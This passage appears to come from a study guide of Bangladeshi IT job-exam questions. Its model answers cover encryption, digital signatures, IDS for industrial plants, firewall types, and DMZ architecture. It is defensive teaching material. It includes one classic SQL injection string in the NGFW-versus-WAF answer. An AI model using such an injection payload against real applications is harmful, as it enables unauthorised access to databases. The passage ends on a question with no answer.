    - Related terms: the **key** is the secret input; the **cipher** is the algorithm; **cryptanalysis** is the attempt to recover plaintext without the key.
    - A **known-plaintext attack** is one where the attacker already has some plaintext and its matching ciphertext and uses the pair to attack the key — which is why a cipher must stay secure even then.

29. **(ক) Data encryption বলতে কী বোঝায়? বহুল ব্যবহৃত কয়েকটি encryption পদ্ধতির নাম লিখুন।** *[16th NTRCA Lecturer (ICT) (ICT): 2019 compact it 1095 (ET: N/A)]*

Answer:

    (a) Data encryption
    - The process of converting readable data into an unreadable coded form using a mathematical algorithm and a key, so that only authorised parties holding the correct key can read it.
    - Its purpose is to protect confidentiality of data both in transit (moving over a network) and at rest (stored on disk or in a database).

    (b) Widely used encryption methods

    Symmetric key algorithms
    - AES (Advanced Encryption Standard) — the current global standard. 128-bit blocks with 128/192/256-bit keys.
    - DES (Data Encryption Standard) — the 1977 standard, now broken due to its 56-bit key.
    - 3DES (Triple DES) — DES applied three times; deprecated.
    - Blowfish and Twofish — free, well-regarded alternatives.
    - RC4 — a stream cipher, now removed from TLS as insecure.

    Asymmetric key algorithms
    - RSA — the most widely used public key algorithm, based on prime factorisation.
    - ECC (Elliptic Curve Cryptography) — the same security as RSA with much smaller keys, used on mobile devices.
    - Diffie-Hellman — key exchange only.
    - DSA / ECDSA — digital signatures only.

    Hash functions (one-way, keyless)
    - SHA-256, SHA-512 — secure and standard.
    - MD5, SHA-1 — broken, no longer acceptable for security.
    - bcrypt, Argon2 — deliberately slow, designed for password storage.

    - Practical note: real systems use hybrid encryption — RSA or ECDH to exchange a key, then AES to protect the data.

   পদ্ধতিগুলো কোথায় বসে
   ![Symmetric and asymmetric encryption shown together with how their keys are used](images/symmetric-vs-asymmetric-gfg.webp)

   ***Data encryption** মানে পাঠযোগ্য তথ্যকে (plaintext) এমন রূপে (ciphertext) বদলে দেওয়া যা চাবি ছাড়া বোঝা যায় না। বহুল ব্যবহৃত পদ্ধতি — **symmetric**: AES, DES, 3DES, Blowfish; **asymmetric**: RSA, ECC, Diffie–Hellman; এবং **hashing** (এক-মুখী): SHA-256, MD5। (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

30. **What is public key encryption? Explain digital signature with example.** *[ICT Ministry Assistant Programmer 2017 compact it 1238-1239 (ET: N/A)]*

Answer:

    (a) Public key encryption
    - An encryption scheme using a mathematically linked key pair: a PUBLIC key distributed openly and a PRIVATE key kept secret.
    - A message encrypted with the receiver's public key can be decrypted only by the receiver's private key, so no secret has to be shared in advance.
    - Algorithms: RSA, ECC, Diffie-Hellman, DSA.

    (b) Digital signature
    - An electronic mechanism that proves who created a message and that it has not been altered. It uses the key pair in the REVERSE direction from encryption — sign with the private key, verify with the public key.

    ![Creating and verifying a digital signature: the document is hashed into a digest, the digest is encrypted with the sender's private key to produce the signature, and the receiver decrypts it with the sender's public key and compares it against a freshly computed hash of the received document](images/digital-signature-gfg.webp)

    *Only the digest is signed, not the whole document — that is why signing a 100 MB file is as fast as signing a one-line message. (Diagram: GeeksforGeeks, "Digital Signatures and Certificates".)*

    Example — a bank loan approval letter
    - The branch manager writes the approval letter and signs it digitally with his private key.
    - The head office receives the letter plus the signature.
    - It hashes the received letter and separately decrypts the signature with the manager's public key.
    - If both digests match, head office knows (a) the letter really came from that manager, (b) not a word has been changed, and (c) the manager cannot later deny sending it.
    - If even one character of the letter were altered in transit, the two digests would differ completely (the avalanche effect) and the signature would fail.

    Three guarantees provided
    - Authentication — only the holder of the private key could have produced the signature.
    - Integrity — any change to the document breaks the match.
    - Non-repudiation — the sender cannot deny having signed it.

31. **b) What is a digital signature? And why is that important?** *[Ministry of Finance Programmer 2013 compact it 1272 (ET: N/A)]*

Answer: A digital signature is a cryptographic value attached to a digital document that proves who created it and that it has not been altered since. It is created by hashing the document and encrypting that hash with the signer's PRIVATE key.

    How it works in brief
    - Sign: `Signature = Encrypt(Hash(document), sender's private key)`
    - Verify: decrypt the signature with the sender's public key to recover the hash, independently hash the received document, and compare. A match confirms validity.

    Why it is important

    - Authentication — it proves the identity of the sender. Only the holder of the private key could have produced that signature.
    - Integrity — any change to the document, even a single character, breaks the hash match, so tampering is immediately detected.
    - Non-repudiation — the signer cannot later deny having signed, because nobody else holds the private key. This is the property a handwritten signature is supposed to provide, and it is what makes digital contracts enforceable.
    - Legal validity — recognised by law. In Bangladesh, digital signatures are legally valid under the ICT Act 2006, with licensed Certifying Authorities issuing certificates under the Controller of Certifying Authorities (CCA).
    - Efficiency — documents are signed and transmitted in seconds, removing courier time, printing and physical storage.
    - Cost saving — no paper, no postage, no physical archive.

    Where it is used
    - SSL/TLS certificates that secure every HTTPS website, signed software updates (so malware cannot pose as a legitimate update), e-tendering and e-GP, income tax and VAT returns, banking instructions, and blockchain transactions.

    - Important distinction: a digital signature is cryptographic and verifiable; a scanned image of a handwritten signature (an "electronic signature") is neither — it can be copied and pasted onto any document.

   What a digital signature proves
   ![The digital signature process: the sender hashes the message and encrypts the hash with their private key; the receiver decrypts it with the sender's public key and compares it against a freshly computed hash](images/digital-signature-gfg.webp)

   *It proves three things at once. **Authentication** — only the holder of the private key could have produced it. **Integrity** — if one byte of the message changed, the fresh hash will not match. **Non-repudiation** — the sender cannot later deny signing, because nobody else has the key. That is why it has legal standing for contracts, tenders, e-filing and software distribution. (Diagram: GeeksforGeeks, "Digital Signatures".)*

## Firewalls & Network Defense (22)

1. **As a cybersecurity analyst at a nuclear power plant, what IDS strategies and steps are required to prevent cyberattacks?** *[NPCBL Sub Assistant Engineer: Cyber Security Analyst Date: 11 July 2026 (ET: N/A)]*

Answer: A nuclear plant is Critical Information Infrastructure with an OT network controlling physical processes — a failure here is a physical hazard, not just data loss, so the IDS strategy is built around that.

   (a) IDS placement
   - NIDS at the IT/OT boundary, in the DMZ, and on each control-network segment, via a SPAN/TAP so it stays passive; HIDS on engineering workstations, HMIs and historian servers; protocol-aware IDS understanding Modbus, DNP3, IEC 61850, OPC-UA (a generic IT IDS can't read them); passive-only monitoring on the safety instrumented system — nothing active goes inline with a safety loop.

   (b) Detection methods
   - Signature-based (catches known ICS malware — Stuxnet, Industroyer, TRITON); anomaly-based (strongest in OT, since industrial traffic is highly repetitive/predictable); protocol whitelisting (only approved commands per device); behavioural (e.g. a workstation writing to a PLC outside a maintenance window).

   (c) Architecture
   - Purdue model segmentation (Level 0/1 field devices up to Level 4/5 enterprise IT) with strict boundaries; a data diode at the IT/OT boundary for one-way outbound data; air-gapped/tightly controlled DMZ between IT and control network; no direct internet access from any OT device.

   (d) Operational steps
   - Baseline normal traffic over a long observation period before enabling anomaly alerts; full asset inventory (device, firmware, comms path); 24/7 SOC trained in ICS, not just IT; SIEM correlation of IDS alerts with physical process data; tested incident-response/safe-shutdown drills; patching in maintenance windows (virtual patching via IPS where a device can't be patched); strict removable-media control (Stuxnet entered via USB); vendor/supply-chain vetting and recorded remote-access sessions; insider-threat monitoring and awareness training.

   - Governing principle: IT prioritises Confidentiality-Integrity-Availability; a nuclear plant prioritises Safety-Availability-Integrity-Confidentiality — every control is judged on whether it could itself endanger the process.

   IDS strategy for a critical plant
   ![An IDS monitoring network traffic and alerting on signatures or anomalies that indicate an intrusion](images/ids-gfg.webp)

   *For an industrial plant the steps are: deploy **NIDS** sensors at the IT/OT boundary and on each critical segment, with **HIDS** on the engineering workstations; build a **baseline** of normal SCADA traffic, because anomaly detection matters more than signatures in a network where traffic is highly repetitive; keep signatures updated for known ICS exploits; tune hard to cut false positives; feed everything into a SIEM with 24/7 monitoring; and rehearse an incident-response plan that can isolate a segment without stopping the physical process. (Diagram: GeeksforGeeks, "Intrusion Detection System (IDS)".)*

2. **What is Packet Filter of Firewall?** *[National Legal Aid Services Organization Assistant Maintenance Engineer 18.10.2025 compact it 1450 (ET: N/A)]*

Answer: A packet-filtering firewall is the simplest type of firewall. It examines each packet INDEPENDENTLY against a set of rules and decides to allow or drop it, without remembering anything about previous packets.

   What it inspects
   - Source IP address and destination IP address
   - Source port and destination port
   - Protocol (TCP, UDP, ICMP)
   - TCP flags such as SYN and ACK
   - The interface the packet arrived on

   It operates at the network and transport layers (OSI layers 3 and 4).

   Example rule set
   ```
   ALLOW  TCP  any -> 192.168.1.10  port 80    (allow web traffic to the web server)
   ALLOW  TCP  any -> 192.168.1.10  port 443
   DENY   TCP  any -> any           port 23    (block Telnet)
   DENY   ALL  any -> any                      (default deny)
   ```

   Advantages
   - Very fast, with minimal performance impact.
   - Simple to implement and cheap.
   - Transparent to users and applications.

   Disadvantages
   - Stateless — it cannot tell whether a packet belongs to an established connection, so return traffic rules must be written manually and are easy to get wrong.
   - Cannot inspect the packet PAYLOAD, so it cannot detect malware or an application-layer attack.
   - Vulnerable to IP spoofing and fragmented-packet attacks.
   - Limited logging and auditing.
   - Does not hide the internal network topology.

   - This is why modern deployments use stateful inspection or next-generation firewalls instead; packet filtering survives mainly as router ACLs for coarse, fast filtering.

   Packet filtering
   ![A firewall checking each packet's header fields against its rule set before forwarding or dropping it](images/firewall-gfg.webp)

   *A **packet filter** is the simplest firewall. It examines each packet's header — source and destination IP, source and destination port, protocol, and flags — against an ordered access list and allows or drops it. It is stateless, so it is very fast and cheap, but it cannot see the payload, cannot tell a reply from an unsolicited packet unless you open the ports permanently, and is defeated by fragmentation and spoofing. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

3. **Write down the difference between Next-Generation Firewall (NGFW) and Web Application Firewall (WAF)?** *[Islami Bank PLC Senior Officer (Network/System) 14.03.2025 compact it 1331 (ET: BUET)]*

| NGFW | WAF |
|---|---|
| নেটওয়ার্ক-ভিত্তিক সুরক্ষা | ওয়েব অ্যাপ্লিকেশন সুরক্ষা |
| Layer 3, 4, 7 | Layer 7 |
| Network-based Attacks (DDoS, Malware, IPS) | Web-based Attacks (SQL Injection, XSS, CSRF) |
| Palo Alto, Fortinet, Cisco Firepower | Cloudflare WAF, AWS WAF, Imperva WAF |

| NGFW | WAF |
|---|---|
| নেটওয়ার্ক-ভিত্তিক সুরক্ষা | ওয়েব অ্যাপ্লিকেশন সুরক্ষা |
| Layer 3, 4, 7 | Layer 7 |
| Network-based Attacks (DDoS, Malware, IPS) | Web-based Attacks (SQL Injection, XSS, CSRF) |
| Palo Alto, Fortinet, Cisco Firepower | Cloudflare WAF, AWS WAF, Imperva WAF |

   Answer: The table given in the question is correct. Expanding on it:

   | Point | NGFW | WAF |
   |---|---|---|
   | Protects | The whole network and all its traffic | One specific web application |
   | OSI layers | 3, 4 and 7 | 7 only |
   | Placement | At the network perimeter or between segments | Directly in front of the web server |
   | Traffic inspected | All protocols — HTTP, FTP, SMTP, DNS, SSH | HTTP and HTTPS only |
   | Attacks blocked | Malware, intrusions, unauthorised applications, some DDoS, C2 traffic | SQL injection, XSS, CSRF, file inclusion, session hijacking, bot abuse |
   | Key features | Application awareness, integrated IPS, deep packet inspection, TLS inspection, user identity, threat intelligence | Request and response inspection, input validation, OWASP Top 10 rule sets, rate limiting, bot mitigation, virtual patching |
   | Understanding of application logic | Knows which application it is, but not the logic inside it | Understands HTTP parameters, cookies, form fields and JSON payloads |
   | Products | Palo Alto, Fortinet FortiGate, Cisco Firepower, Check Point | Cloudflare WAF, AWS WAF, Imperva, F5 ASM, ModSecurity |

   Why BOTH are needed
   - An NGFW cannot see that `id=1' OR '1'='1` inside an HTTP parameter is an SQL injection — to the NGFW it is simply legitimate HTTPS traffic to port 443 from an allowed source.
   - A WAF cannot stop a port scan, an SSH brute force or malware spreading laterally on the internal network.
   - They defend different layers, so a bank deploys an NGFW at the perimeter AND a WAF in front of its internet banking application.

4. **Bangladesh Bank have client server and the communication with Mail Server, DNS server, Web server. Bangladesh Bank want to ensure the security using firewall on those server. Draw a diagram with the scenario.** *[Bangladesh Bank Assistant Director (ICT) 07.02.2025 compact it 1323 (ET: DU)]*

Answer: The correct design is a dual-firewall DMZ architecture — public-facing servers in a DMZ, internal systems behind a second firewall.

   ```
                            INTERNET  (untrusted)
                                  |
                      +-----------------------+
                      |  EXTERNAL FIREWALL    |   NGFW + IPS
                      +-----------------------+
                                  |
        +------------------- D M Z  (semi-trusted) --------------------+
        |   Web server      Mail server (MX)      Public DNS server    |
        |   Reverse proxy   Anti-spam gateway                          |
        +--------------------------------------------------------------+
                                  |
                      +-----------------------+
                      |  INTERNAL FIREWALL    |   different vendor
                      +-----------------------+
                                  |
                           Core switch
                 /               |               \
        Client LAN        Internal mail       Core banking
        (VLAN per dept)   and file servers    servers + DB (most
                                              restricted VLAN)

   Why this layout
     - Anything the public must reach lives in the DMZ, never on the LAN.
     - A compromised web or mail server is still behind a SECOND firewall,
       so it cannot reach the core banking servers directly.
     - Two firewalls from DIFFERENT vendors: one vulnerability cannot open both.
     - The internal DNS resolver is separate from the public one (split DNS).
   ```

   Firewall rules for this scenario

   | Source | Destination | Port | Action |
   |---|---|---|---|
   | Internet | Web server (DMZ) | 443 | ALLOW |
   | Internet | Mail server (DMZ) | 25, 587 | ALLOW |
   | Internet | DNS server (DMZ) | 53 | ALLOW |
   | Internet | Internal LAN | any | DENY |
   | DMZ | Internal database | 1433/1521 only, from the web server only | ALLOW (restricted) |
   | DMZ | Internal LAN | anything else | DENY |
   | Internal LAN | Internet | 80, 443 | ALLOW via proxy |
   | Any | Any | everything else | DENY (default deny) |

   Why this design
   - The DMZ is the key idea. Public servers must be reachable from the internet, so if one is compromised the attacker lands in the DMZ — not on the core banking network.
   - The internal firewall blocks any path from a compromised DMZ server into the LAN, except one tightly restricted database port.
   - Default deny — everything not explicitly permitted is blocked.
   - Additional layers: IPS on both firewalls, a WAF in front of the web server, mail gateway filtering, DNSSEC, TLS everywhere, and centralised logging to a SIEM.

5. **What is Demilitarized Zone (DMZ) and sandbox for security test?** *[PGCB Assistant Engineer (CSE) 17.05.2024 compact it 398 (ET: BUET)]*

Answer:

   (a) DMZ (Demilitarized Zone)
   - A separate network segment that sits between the untrusted internet and the trusted internal LAN, holding the servers that must be reachable from outside.
   - The internet is untrusted, the DMZ is semi-trusted, and the internal LAN is trusted.
   - Servers placed in a DMZ: web server, mail server, DNS server, FTP server, proxy, VoIP gateway.

   ![A dual-firewall DMZ: the internet connects to an external firewall, which leads to the DMZ holding the public web, mail and DNS servers, and a second internal firewall separates the DMZ from the private LAN](images/dmz-architecture.png)

   *The DMZ is the compromise between "the public must reach these servers" and "the public must never reach the LAN". A server in the DMZ can be attacked, but a second firewall still stands between the attacker and everything that matters. (Diagram: GeeksforGeeks, "What is DMZ (Demilitarized Zone)?".)*

   - Purpose: if a public server is compromised, the attacker is contained in the DMZ. The second firewall prevents them from reaching the internal network, so the breach is limited.
   - Two designs: single firewall with three interfaces (cheaper, one device is a single point of failure) and dual firewall (stronger, preferably from two different vendors so one vulnerability does not defeat both).

   (b) Sandbox for security testing
   - An isolated, controlled environment in which untrusted code or files can be executed and observed without any risk to the real system or network.

   - How it works: the suspicious file is run inside a virtual machine or container that is cut off from production. Its behaviour is recorded — files created, registry keys changed, network connections attempted, processes spawned.
   - Uses: malware analysis, testing unknown email attachments before delivery, browser and application isolation, and testing patches before deployment.
   - Advantages: detects zero-day and unknown malware by BEHAVIOUR rather than signature, and any damage is discarded with the sandbox.
   - Limitations: modern malware often detects that it is inside a sandbox (checking for VM artefacts, mouse movement or a delay timer) and stays dormant. Sandboxing also adds latency.
   - Examples: Cuckoo Sandbox, Any.Run, FireEye, Windows Sandbox.

6. **Different types of network firewalls. Explain NGFW compared to traditional firewall.** *[Combined Bank Assistant Maintenance Engineer/ Assistant Engineer (IT) 24.02.2024 compact it 301 (ET: BIBM)]*

Answer:

   (a) Types of network firewall

   | Type | OSI layer | What it inspects |
   |---|---|---|
   | Packet filtering | 3, 4 | IP addresses, ports, protocol. Stateless |
   | Stateful inspection | 3, 4 | The same, PLUS a state table of active connections |
   | Circuit-level gateway | 5 | TCP handshakes; verifies the session, not the content |
   | Application-level gateway (proxy) | 7 | Full application payload; acts as intermediary |
   | Next-Generation Firewall (NGFW) | 3-7 | Everything above, plus application identity, users and threat intelligence |
   | Web Application Firewall | 7 | HTTP/HTTPS requests to a specific web application |

   Also classified as hardware firewalls (appliances protecting a network) and software firewalls (host-based, protecting one machine).

   (b) NGFW compared with a traditional firewall

   | Point | Traditional firewall | NGFW |
   |---|---|---|
   | Basis of decision | IP address and port number | Application identity, user identity, content |
   | Layers | 3 and 4 | 3 to 7 |
   | Application awareness | None — port 443 is just "HTTPS" | Distinguishes Facebook from Salesforce, both on 443 |
   | Encrypted traffic | Passes through unexamined | TLS/SSL inspection decrypts and inspects |
   | IPS | Separate appliance | Integrated |
   | Malware detection | None | Antivirus, sandboxing, threat intelligence feeds |
   | User identity | IP address only | Integrates with Active Directory to see the actual user |
   | Policy example | "Allow port 443" | "Allow Sales team to use Salesforce, block file uploads to personal cloud storage" |

   Why NGFW became necessary
   - Almost all modern traffic now runs over ports 80 and 443. A traditional firewall that only sees "port 443 allowed" is effectively blind — malware command-and-control, data exfiltration and unauthorised applications all travel over the same permitted port.
   - NGFW closes that gap by identifying WHAT application is running and WHO is running it, not merely which port is in use.

7. **What is Firewall? Discuss about different types of Firewall.** *[Sonali & Janata Bank Officer (IT) 14.10.2023 compact it 528 (ET: MIST)]*

Answer: A firewall is a network security device — hardware, software or both — that monitors incoming and outgoing traffic and permits or blocks it according to a defined rule set. It is the barrier between a trusted internal network and an untrusted external one.

   Types of firewall

   (a) Packet filtering firewall (Layer 3-4)
   - Examines each packet independently against rules on IP address, port and protocol.
   - Fast and cheap, but stateless and cannot inspect payload.

   (b) Stateful inspection firewall (Layer 3-4)
   - Maintains a state table of active connections, so return traffic for an established session is allowed automatically.
   - Far more secure than packet filtering and is the modern baseline.

   (c) Circuit-level gateway (Layer 5)
   - Verifies the TCP handshake to confirm a session is legitimate, but does not inspect the content. Low overhead, limited protection. SOCKS proxies work this way.

   (d) Application-level gateway / proxy firewall (Layer 7)
   - Acts as an intermediary — the client talks to the proxy, and the proxy talks to the server. It inspects the full application payload.
   - Most secure and hides the internal topology, but slow and not transparent.

   (e) Next-Generation Firewall (NGFW)
   - Combines stateful inspection with integrated IPS, application awareness, user identity, TLS inspection, malware sandboxing and threat intelligence.
   - The standard for enterprise perimeters today.

   (f) Web Application Firewall (WAF)
   - Protects one web application from SQL injection, XSS, CSRF and other OWASP Top 10 attacks by inspecting HTTP requests.

   By deployment
   - Hardware firewall — a dedicated appliance protecting the whole network.
   - Software firewall — installed on a host, protecting that one machine (Windows Defender Firewall, iptables).
   - Cloud firewall (FWaaS) — delivered as a service, protecting cloud workloads.

   - Practical design: a bank uses an NGFW at the perimeter, stateful firewalls between internal segments, host firewalls on servers, and a WAF in front of internet banking — defence in depth rather than a single device.

   The types of firewall
   ![A firewall placed between the internal network and the internet, inspecting every packet against a rule set and allowing or blocking it](images/firewall-gfg.webp)

   *A firewall is the checkpoint between a trusted network and an untrusted one; every packet is matched against an ordered rule set and allowed or dropped. Types, in order of sophistication: **packet-filtering** (checks headers only — fast, stateless), **stateful inspection** (tracks whole connections), **application-level gateway / proxy** (understands HTTP, FTP and inspects content), **circuit-level gateway** (verifies TCP handshakes), and **next-generation firewall** (adds deep packet inspection, IPS, application awareness and user identity). (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

8. **Draw a diagram of LAN including network Firewall. Why is firewall important in network security? List 5 major types of network firewalls. Differentiate between Traditional Firewall and Next Generation Firewall.** *[Rupali Bank Ltd. Assistant Network Engineer 04.11.2023 compact it 532 (ET: MIST)]*

Answer:

   (a) LAN diagram with firewall
   ```
                              INTERNET
                                  |
                           +-------------+
                           |   Router    |   (edge, with ACLs)
                           +-------------+
                                  |
                    +---------------------------+
                    |   FIREWALL  /  NGFW       |  <- the only path in or out
                    +---------------------------+
                        |                   |
             +----------+--------+          |
             |       D M Z       |          |
             | Web  Mail  DNS    |          |
             +-------------------+          |
                                            |
                                   +-----------------+
                                   |   Core Switch   |
                                   +-----------------+
                                /       |        \        \
                           PC-1      PC-2      Printer   File / DB
                                                          server
                         (internal LAN - trusted zone)
   ```
   - The firewall sits between the router and the internal switch, so ALL traffic entering or leaving the LAN passes through it. Public servers sit in a separate DMZ interface.

   (b) Why a firewall is important
   - Blocks unauthorised access from the internet into the internal network.
   - Enforces security policy — only explicitly permitted traffic passes; everything else is denied.
   - Prevents malware entry and blocks outbound command-and-control traffic from an infected host.
   - Protects internal servers by exposing only the required ports.
   - Logging and auditing — a record of who connected where, needed for investigation and compliance.
   - Network segmentation — limits how far an attacker can move after a breach.
   - Hides internal structure through NAT, so internal addresses are not visible outside.
   - Regulatory requirement — mandated by the Bangladesh Bank ICT Security Guideline and PCI DSS.

   (c) Five major types
   - Packet filtering firewall, Stateful inspection firewall, Circuit-level gateway, Application-level gateway (proxy), Next-Generation Firewall.

   (d) Traditional vs Next-Generation firewall

   | Point | Traditional Firewall | Next-Generation Firewall |
   |---|---|---|
   | Decision basis | IP address, port, protocol | Application, user, content, threat intelligence |
   | OSI layers | 3 and 4 | 3 to 7 |
   | Deep packet inspection | No | Yes |
   | Encrypted traffic | Not inspected | TLS decryption and inspection |
   | IPS | Separate device | Built in |
   | Malware detection | No | Antivirus and sandboxing built in |
   | User awareness | IP address only | Integrated with Active Directory |
   | Cost and performance | Cheaper, faster | Costlier, more processing required |

9. **What is firewall and why it is used?** *[Dhaka Mass Transit Company Limited (DMTCL) Assistant Engineer (ICT) 27.01.2023 compact it 475 (ET: N/A)]*

Answer: A firewall is a network security system that monitors and controls incoming and outgoing network traffic based on predetermined security rules, forming a barrier between a trusted internal network and untrusted external networks.

   Why it is used
   - Block unauthorised access — prevents attackers on the internet from reaching internal systems.
   - Enforce security policy — implements a default-deny rule so only approved traffic passes.
   - Prevent malware and intrusion — blocks known malicious traffic entering, and command-and-control traffic leaving.
   - Protect servers — exposes only the required ports of each server, closing everything else.
   - Control internal usage — restricts staff access to non-work sites and applications.
   - Monitoring and logging — records connection attempts for investigation, forensics and compliance.
   - Network segmentation — separates finance, HR and guest networks so a breach in one does not spread.
   - Hide internal addresses using NAT.
   - Support VPN — many firewalls terminate site-to-site and remote-access VPN tunnels.

   - Important limitation: a firewall cannot stop an attack that arrives through traffic it is configured to allow — a phishing email over permitted HTTPS, or an insider misusing legitimate access. It is one layer of defence in depth, not a complete solution.

   Where it sits
   ![A firewall between an internal LAN and the internet, filtering traffic in both directions](images/firewall-gfg.webp)

   *A firewall monitors and controls traffic crossing the network boundary using a rule set. It is used to block unwanted inbound connections, restrict what internal hosts may reach, enforce policy by user or application, hide the internal addressing with NAT, and log everything for investigation. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

10. **What is the function of a firewall?** *[BCC Assistant Programmer 11.11.2023 compact it 545 (ET: N/A)]*

Answer: The primary function of a firewall is to filter network traffic — inspecting every packet entering or leaving a network and allowing or blocking it according to a defined rule set.

    Its specific functions
    - Traffic filtering — permit or deny based on source and destination IP, port and protocol.
    - Access control — enforce which users and systems may reach which resources.
    - Connection state tracking — a stateful firewall records active sessions so return traffic is recognised as legitimate.
    - Network Address Translation (NAT) — hides internal addresses behind a public IP.
    - Logging and alerting — records all connections and raises alerts on policy violations.
    - VPN termination — establishes and manages encrypted tunnels for remote access.
    - Application control (NGFW) — identifies and controls specific applications regardless of port.
    - Intrusion prevention (NGFW) — detects and blocks known attack signatures.
    - Content and URL filtering — blocks access to prohibited categories of website.

    - In one line: a firewall is the enforcement point where a written security policy becomes an actual technical control.

   What it actually does
   ![A firewall inspecting traffic between the internal network and the internet against its rule set](images/firewall-gfg.webp)

   *Functions: **filter** packets by source, destination, port and protocol; **track** connection state so replies to approved requests are allowed back; **translate** addresses (NAT); **log and alert** on what it blocks; and on a next-generation firewall, **inspect content** and enforce per-application and per-user policy. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

11. **DMZ and firewall placement in a diagram. (Approximate)** *[MGMCL Assistant Manager (ICT) 20.05.2022 compact it 651 (ET: BUET)]*

Answer: Two standard architectures.

    Design A — dual firewall (screened subnet), the more secure option
    ![A dual-firewall DMZ: the untrusted internet reaches an external firewall, then the semi-trusted DMZ holding the web, mail, DNS and FTP servers, then an internal firewall, and finally the trusted internal LAN](images/dmz-architecture.png)

    *Three zones, two firewalls: untrusted → semi-trusted → trusted. Traffic from the internet may enter the DMZ but can never reach the LAN in one step. (Diagram: GeeksforGeeks, "What is DMZ (Demilitarized Zone)?".)*
    - Two firewalls, ideally from different vendors so a single vulnerability cannot defeat both.
    - An attacker who compromises a DMZ server still faces a second firewall before reaching the LAN.

    Design B — single firewall with three legs (three-legged DMZ)
    ```
              Internet
                 |
            +----------+
            | Firewall |
            +----------+
             /        \
          DMZ          Internal LAN
    (Web, Mail, DNS)   (DB, workstations)
    ```
    - One firewall with three interfaces: external, DMZ and internal. Cheaper, but the single device is a single point of failure.

    Rule principles for either design
    - Internet → DMZ: allow ONLY the specific service ports (80, 443, 25, 53).
    - Internet → Internal LAN: DENY everything.
    - DMZ → Internal LAN: deny by default; allow only one restricted path, such as the web server to the database on one port.
    - Internal LAN → Internet: allow outbound through a proxy.
    - Default action for anything not matched: DENY.

12. **What is Blacklist and Whitelist? Write down the difference between Black list and White list.** *[SPCB Sub-Assistant Programmer 2022 compact it 737 (ET: N/A)]*

Answer:
    - Blacklist — a list of entities that are explicitly BLOCKED. Everything else is allowed by default.
    - Whitelist — a list of entities that are explicitly ALLOWED. Everything else is blocked by default.

    | Point | Blacklist | Whitelist |
    |---|---|---|
    | Default action | Allow | Deny |
    | The list contains | What is forbidden | What is permitted |
    | Security level | Lower | Much higher |
    | Protection against unknown threats | None — a new threat is not on the list, so it is allowed | Full — anything unknown is blocked |
    | Maintenance effort | Constant — the list must grow with every new threat | Higher at setup, lower afterwards |
    | Flexibility | High — users can access anything not listed | Low — every legitimate need must be approved |
    | False positives | Few | Many, especially at first |
    | Usability | Convenient | Restrictive, can frustrate users |
    | Examples | Antivirus signature lists, spam blocklists, blocked-website lists | Application whitelisting, IP whitelisting for admin access, permitted-software lists |

    - Whitelisting is fundamentally more secure because it implements default deny. A blacklist can only stop what is already known, which is why it fails against zero-day attacks.
    - In practice both are used together: whitelist for high-security zones such as a bank's server network, and blacklist for general user internet access where whitelisting would be unmanageable.

13. **What is DMZ in data center? Describe using diagram? Write the network devices in this system?** *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 compact it 756 (ET: N/A)]*

Answer: In a data centre, a DMZ is a separate, isolated network segment that hosts the servers which must be reachable from the internet, kept apart from the internal trusted network by firewalls.

    Diagram
    ```
                                 INTERNET
                                     |
                            +-----------------+
                            |   Edge Router   |
                            +-----------------+
                                     |
                       +---------------------------+
                       |  External Firewall / NGFW |
                       +---------------------------+
                                     |
                            +-----------------+
                            |  Load Balancer  |
                            +-----------------+
                                     |
                            +-----------------+
                            |   DMZ Switch    |
                            +-----------------+
                       /         |         |        \
                  Web-1      Web-2      Mail      Public DNS
                  server     server     server      server
                                     |
                       +---------------------------+
                       |  Internal Firewall        |
                       +---------------------------+
                                     |
                            +-----------------+
                            |   Core Switch   |
                            +-----------------+
                          /          |          \
                 Application     Database     Backup /
                   servers        cluster     storage (SAN)

    Network devices in this system
      Edge router, external firewall (NGFW with IPS/IDS), load balancer,
      DMZ switch, internal firewall, core switch, access switches,
      web / mail / DNS servers, application servers, database cluster,
      SAN or NAS storage, and out-of-band management switch.
    ```

    Network devices in this system

    | Device | Role |
    |---|---|
    | Edge router | Connects to the ISP, performs initial routing and basic filtering |
    | External firewall (NGFW) | Controls all traffic between internet and DMZ; runs IPS and application control |
    | Load balancer | Distributes incoming requests across web servers, and provides SSL offloading |
    | Reverse proxy / WAF | Terminates client connections and inspects HTTP for application attacks |
    | DMZ switch | Layer 2 connectivity within the DMZ, with VLAN separation |
    | Internal firewall | Controls the DMZ-to-internal path; the critical containment boundary |
    | Core switch | High-speed backbone of the internal network |
    | IDS/IPS sensors | Monitor traffic on a mirror port for intrusion |
    | VPN concentrator | Terminates remote-access and site-to-site tunnels |
    | SIEM collector | Aggregates logs from every device |

    Why the DMZ matters
    - Public servers MUST be reachable and are therefore the most likely to be compromised. Placing them in a DMZ means a successful attack on the web server does not automatically give access to the core banking database.

14. **Difference between blacklisting and whitelisting. Which is more secure and why?** *[PGCB Assistant Engineer (CSE) 30.09.2021 compact it 864 (ET: BUET)]*

Answer:

    | Point | Blacklisting | Whitelisting |
    |---|---|---|
    | Approach | Deny what is known bad, allow everything else | Allow what is known good, deny everything else |
    | Default policy | Permit | Deny |
    | Unknown item | Allowed | Blocked |
    | Zero-day protection | None | Strong |
    | Maintenance | Continuous — must chase every new threat | Front-loaded — approve the known-good set once |
    | Usability | Convenient for users | Restrictive; every new requirement needs approval |
    | Best for | Open environments, general web browsing | High-security zones, servers, ICS, ATMs, kiosks |

    Whitelisting is significantly more secure. Reasons:

    - It implements default deny, the fundamental principle of secure design. Anything not explicitly approved cannot run or connect.
    - It stops unknown and zero-day threats. A blacklist can only block what has already been identified and catalogued; a brand-new malware sample is simply not on it, so it passes.
    - The problem is bounded. The set of legitimate applications in an organisation is finite and knowable; the set of malicious ones is infinite and grows daily. Defending a finite set is achievable; chasing an infinite one is not.
    - It resists polymorphic malware, which changes its signature specifically to evade blacklists.
    - Failure mode is safe. If the whitelist is incomplete, something legitimate is blocked — inconvenient but harmless. If a blacklist is incomplete, something malicious runs — which is a breach.

    Why blacklisting is still used
    - Whitelisting is impractical where legitimate need is unpredictable, such as general internet browsing for thousands of users.
    - Real deployments combine both: application whitelisting on servers and ATMs, blacklisting for user web access, with a firewall applying default-deny at the network layer.

15. **Write difference between Antivirus and Firewall.** *[BREB Assistant General Manager (IT) 2021 compact it 934 (ET: N/A)]*

Answer:

